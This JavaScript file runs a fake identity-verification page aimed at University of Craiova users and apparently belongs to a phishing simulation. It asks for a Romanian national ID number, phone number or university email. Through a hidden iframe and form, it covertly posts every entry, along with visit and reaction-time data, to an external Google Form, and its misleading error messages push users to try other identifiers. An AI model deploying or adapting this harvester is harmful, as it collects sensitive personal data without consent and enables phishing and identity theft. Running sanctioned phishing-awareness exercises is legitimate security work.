var FORM_ID = "1FAIpQLSdWXlhdmEPK7-LM19T3I-6A0VuazQAnpHmlHspRdSqmMr0FXA";

var entryEvent = "entry.2087877708";
var entryUser = "entry.564419686";
var entryTimestamp = "entry.1170617767";

// ===== TIME START =====
var pageOpenTime = Date.now();

// ===== HELP FUNCTION =====
function sendToGoogleForms(eventType, username, extraTime) {

    var ts = new Date().toISOString().replace("T", " ").substring(0, 19);

    var iframe = document.createElement("iframe");
    iframe.style.display = "none";
    iframe.name = "fr" + Date.now();
    document.body.appendChild(iframe);

    var f = document.createElement("form");
    f.method = "POST";
    f.action = "https://docs.google.com/forms/d/e/" + FORM_ID + "/formResponse";
    f.target = iframe.name;

    var e1 = document.createElement("input");
    e1.type = "hidden";
    e1.name = entryEvent;
    e1.value = eventType;

    var e2 = document.createElement("input");
    e2.type = "hidden";
    e2.name = entryUser;
    e2.value = username || "";

    var e3 = document.createElement("input");
    e3.type = "hidden";
    e3.name = entryTimestamp;
    e3.value = ts + (extraTime ? " | reaction: " + extraTime + "s" : "");

    f.appendChild(e1);
    f.appendChild(e2);
    f.appendChild(e3);

    document.body.appendChild(f);
    f.submit();
}

// ===== PAGE OPENED (once per browser) =====
if (!localStorage.getItem("page_opened_sent")) {
    sendToGoogleForms("page_opened", "");
    localStorage.setItem("page_opened_sent", "1");
}

// ===== IMPORTANT FLAGS =====
let successAlreadySent = false;

$(document).ready(function () {

    $("#frmVerCnp").on("submit", function (event) {
        event.preventDefault();

        var inputVal = $("#inputCNP").val().trim().toLowerCase();
        var errorContainer = $("#frmErrorMsg");
        var errorText = $("#frmErrorMsg span");

        errorContainer.hide();

        // ===== VALIDATION RULES =====
        var cnpPattern = /^\d{13}$/;
        var phonePattern = /^(07\d{8}|02\d{8}|03\d{8}|\+407\d{8})$/;

        var isStudent = /^[a-z\-]+\.[a-z\-]+\.[a-z0-9]{3}@student\.ucv\.ro$/.test(inputVal);
        var isProfessor = /^[a-z\.\-]+@(edu\.ucv\.ro|inf\.ucv\.ro|ucv\.ro|adm\.ucv\.ro)$/.test(inputVal);

        // ===== USER ENTERED (ONLY VALID ATTEMPTS) =====
        if (inputVal.length > 3) {
            sendToGoogleForms("user_entered", inputVal);
        }

        // ===== REACTION TIME =====
        var reactionTime = ((Date.now() - pageOpenTime) / 1000).toFixed(2);

        // ===== SUCCESS FUNCTION (ANTI DUPLICATE) =====
        function success(type) {

            if (successAlreadySent) return; // IMPORTANT: no duplicates
            successAlreadySent = true;

            sendToGoogleForms(
                "login_success_" + type,
                inputVal,
                reactionTime
            );
        }

        // ===== VALIDATION LOGIC =====
        if (cnpPattern.test(inputVal)) {
            success("cnp");
            window.location.href = "simulare.html?tip_cont=cnp";
            return;
        }

        if (phonePattern.test(inputVal)) {
            success("phone");
            window.location.href = "simulare.html?tip_cont=telefon";
            return;
        }

        if (isStudent) {
            success("student");
            window.location.href = "simulare.html?tip_cont=student";
            return;
        }

        if (isProfessor) {
            success("professor");
            window.location.href = "simulare.html?tip_cont=cadru_didactic";
            return;
        }

        // ===== ERRORS =====
        if (inputVal.length <= 3) {
            errorText.html(
                "Cod invalid sau incomplet.<br>Încercați din nou."
            );
        } else {
            errorText.html(
                "Codul introdus nu se regăsește în baza de date.<br>" +
                "Verificați datele sau încercați altă metodă."
            );
        }

        errorContainer.show();
    });
});
